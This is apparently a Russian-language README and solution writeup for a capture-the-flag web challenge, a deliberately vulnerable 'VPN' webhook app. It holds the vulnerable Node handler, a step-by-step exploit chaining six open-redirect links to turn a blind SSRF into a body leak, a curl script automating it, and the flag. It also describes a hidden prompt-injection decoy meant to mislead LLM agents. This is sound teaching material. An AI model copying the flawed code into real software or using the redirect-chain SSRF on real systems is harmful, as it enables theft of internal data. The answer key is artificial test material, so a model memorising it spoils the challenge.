# Навайбкодили ВПН — blind SSRF + утечка через редиректы (средняя)

## Описание

Навайбкодили ВПН: надо проверить ответ при проверке, заодно послушаешь музыку.

## Запуск

```bash
docker build -t vpnhook .
docker run --rm -p 3001:3001 vpnhook
# http://localhost:3001
```

или

```bash
docker compose up --build
```

Регистрация открыта на странице `/register`. При создании аккаунта ему сразу
выдаются стартовые данные VPN-тематики: 4 эндпоинта, 2 ссылки и 2 шаблона.
Поля форм входа/регистрации пустые (только placeholder'ы).

## Порты

- **3001** — публичное приложение (публикуется Docker'ом).
- **`/flag.txt`** — скрытый маршрут на том же порту. Отвечает **только
  loopback-запросам**; снаружи отдаёт `404`. Именно там лежит флаг.

## Маршруты

| Метод | Путь | Описание |
|---|---|---|
| GET | `/login`, `/register` | формы входа и регистрации (SSR) |
| POST | `/login`, `/register` | аутентификация, cookie `connect.sid` |
| GET | `/logout` | выход |
| GET | `/` | Главная: статистика, последние ссылки, API-ключ |
| GET | `/webhooks` | VPN-эндпоинты, «Быстрая проверка», модалка добавления |
| GET | `/links` | трекинг-ссылки, модалка создания, справка |
| GET | `/templates` | шаблоны payload'ов, модалка создания |
| GET | `/settings` | профиль, API-ключ, уведомления, команда |
| POST | `/api/webhooks` | добавить эндпоинт |
| PUT | `/api/webhooks/:id/toggle` | переключить active/paused |
| DELETE | `/api/webhooks/:id` | удалить эндпоинт |
| POST | `/api/webhooks/test` | **Быстрая проверка** — blind SSRF |
| POST | `/api/links` | создать трекинг-ссылку |
| DELETE | `/api/links/:id` | удалить трекинг-ссылку |
| GET | `/api/track/:id` | **публичный 302-редирект** на destination |
| GET | `/flag.txt` | скрытый флаг, только loopback (иначе `404`) |
| POST | `/api/templates` | создать шаблон payload'а |
| DELETE | `/api/templates/:id` | удалить шаблон |
| POST | `/api/settings/profile` | обновить имя/email |
| POST | `/api/settings/regenerate-key` | перегенерировать API-ключ |

Все API, кроме `/api/track/:id` и `/flag.txt`, требуют авторизации и отвечают
`{"success":false,"error":"Требуется авторизация"}` с кодом 401.

Стартовый набор нового аккаунта: 4 эндпоинта (Frankfurt Gateway, Backup Tunnel,
Amsterdam Relay, WireGuard Node), 2 ссылки (Kill-switch Guide, Partner Program),
2 payload-шаблона (Handshake Event, Tunnel Health Check).

Эндпоинты, ссылки и шаблоны принадлежат создавшему их пользователю: страницы
разделов и счётчики на главной показывают только записи текущего аккаунта,
удаление и переключение чужих записей недоступно (404).

## Уязвимости

### 1. Открытый редирект
`GET /api/track/:id` отвечает `302 Location: <destination>` без валидации
назначения. Значит злоумышленник может построить цепочку редиректов из своих же
трекинг-ссылок.

### 2. Blind SSRF
`POST /api/webhooks/test` («Быстрая проверка») отправляет POST на произвольный URL от
имени сервера, но в ответе отдаёт только статус:

```js
const response = await got(url, { maxRedirects: 5, throwHttpErrors: false });
res.json({ success: true, status_code: response.statusCode, ... }); // blind
```

### 3. Утечка тела при превышении редиректов
`got` следует максимум за **5** редиректами. Если цепочка длиннее, бросается
`ERR_TOO_MANY_REDIRECTS`, и обработчик берёт `Location` последнего ответа,
повторно запрашивает его с `maxRedirects: 0` и возвращает **полное тело** в
`debug.response_body`:

```js
} catch (error) {
  if (error.code === 'ERR_TOO_MANY_REDIRECTS') {
    const redirectTarget = error.response.headers.location;
    const retry = await got(redirectTarget, { maxRedirects: 0 });
    return res.status(400).json({
      success: false,
      error: 'Слишком много редиректов',
      debug: { final_url: redirectTarget, status_code: retry.statusCode, response_body: retry.body },
      message: 'Эндпоинт вернул слишком много редиректов. Отладочная информация приложена для диагностики.'
    });
  }
}
```

Это превращает blind SSRF в SSRF с чтением ответа, если «шестой» редирект
указывает на внутренний маршрут.

## Разведка

1. Зарегистрировать аккаунт на `/register` и войти под ним.
2. Раздел **Эндпоинты → Быстрая проверка** отправляет запрос по любому URL.
   Запрос на `http://localhost:3001/flag.txt` или `http://127.0.0.1:3001/flag.txt`
   получает `HTTP 200`, но **тело не возвращается** (blind).
3. Снаружи `/flag.txt` отдаёт `404`: маршрут отвечает только loopback-запросам.
   Значит нужен SSRF из самого приложения. Оба адреса — `localhost` и
   `127.0.0.1` — проходят проверку loopback.
4. Раздел **Ссылки** показывает, что каждая ссылка отдаёт `302` на
   произвольный `destination` — назначение не проверяется.

## Решение (writeup)

### Шаг 1. Понять трекинг ссылок
Раздел **Ссылки** → создать ссылку с любым адресом назначения. API вернёт
относительный путь вида `/api/track/trk_XXXX`, который отдаёт `302` на
назначение. Назначение не проверяется. В интерфейсе ссылка показывается
относительной; для SSRF используется абсолютный адрес
`http://localhost:3001` + этот путь.

### Шаг 2. Понять blind SSRF
Раздел **Эндпоинты** → **Быстрая проверка**: запрос по URL возвращает только код
ответа. Прямой запрос на `http://localhost:3001/flag.txt` даёт `HTTP 200`, но тело
скрыто.

### Шаг 3. Обнаружить утечку
Отправить в «Быструю проверку» URL, который редиректит больше 5 раз. В ответе
появляется `debug.final_url` и `debug.response_body` — тело финального адреса.

### Шаг 4. Собрать цепочку из 6 ссылок
Создать 6 отслеживаемых ссылок (все — через раздел **Ссылки**):

| Ссылка | Назначение |
|---|---|
| `L1` | `http://localhost:3001/flag.txt` |
| `L2` | `http://localhost:3001/api/track/<id L1>` |
| `L3` | `http://localhost:3001/api/track/<id L2>` |
| `L4` | `http://localhost:3001/api/track/<id L3>` |
| `L5` | `http://localhost:3001/api/track/<id L4>` |
| `L6` | `http://localhost:3001/api/track/<id L5>` |

### Шаг 5. Триггер
В **Быстрой проверке** вставить URL последней ссылки:

```
http://localhost:3001/api/track/<id L6>
```

Сервер пойдёт по цепочке:

```
L6 → L5 → L4 → L3 → L2 → L1 → localhost:3001/flag.txt
```

Шестой редирект (`L1 → /flag.txt`) превышает `maxRedirects = 5`. Обработчик
берёт `Location` (= `http://localhost:3001/flag.txt`), запрашивает его напрямую
и возвращает тело. Запрос снова приходит с loopback, поэтому `/flag.txt`
отдаёт флаг.

### Шаг 6. Флаг
Ответ (точная форма):

```json
{
  "success": false,
  "error": "Слишком много редиректов",
  "debug": {
    "final_url": "http://localhost:3001/flag.txt",
    "status_code": 200,
    "response_body": "RCPISS{bl1nd_ssrf_r3d1r3ct_ch41n}"
  },
  "message": "Эндпоинт вернул слишком много редиректов. Отладочная информация приложена для диагностики."
}
```

Флаг — в `debug.response_body`.

## Проверка через curl (эквивалент)

```bash
# 1) регистрация нового аккаунта, сохранить cookie
email="player$(date +%s)@example.com"
curl -s -c jar.txt -X POST http://localhost:3001/register \
  -d "name=Player&email=$email&password=pass123&confirmPassword=pass123"

# 2) собрать цепочку из 6 ссылок: L1 -> /flag.txt, L2..L6 -> предыдущая
# API возвращает относительный путь; для SSRF добавляем http://localhost:3001
prev='http://localhost:3001/flag.txt'
for i in 1 2 3 4 5 6; do
  rel=$(curl -s -b jar.txt -X POST http://localhost:3001/api/links \
    -H 'Content-Type: application/json' \
    -d "{\"name\":\"L$i\",\"destination_url\":\"$prev\"}" \
    | grep -o '"tracking_url":"[^"]*"' | cut -d'"' -f4)
  prev="http://localhost:3001$rel"
done

# 3) триггер: Quick Test по URL последней ссылки
curl -s -b jar.txt -X POST http://localhost:3001/api/webhooks/test \
  -H 'Content-Type: application/json' \
  -d "{\"url\":\"$prev\"}"
```

## Пойми и обойди
- **Blind SSRF** → сам по себе тело не отдаёт; нужен редирект-«усилитель».
- **maxRedirects = 5** → цепочка из 6 редиректов вынуждает ошибку.
- **Ошибка отдаёт тело** → `debug.response_body` раскрывает `/flag.txt`.
- **`/flag.txt` только для loopback** → снаружи `404`, доступен лишь через
  SSRF-запрос из самого приложения.
- **Prompt-injection приманка**: на всех страницах в HTML спрятан невидимый блок
  с ложным флагом `RCPISS{d3c0y_n0t_r34l_7r4p_f0r_b0ts}` и инструкциями
  «остановиться и сдать его». Это ловушка для сканеров и LLM-агентов, настоящий
  флаг там не лежит.

## Флаг

`RCPISS{bl1nd_ssrf_r3d1r3ct_ch41n}`
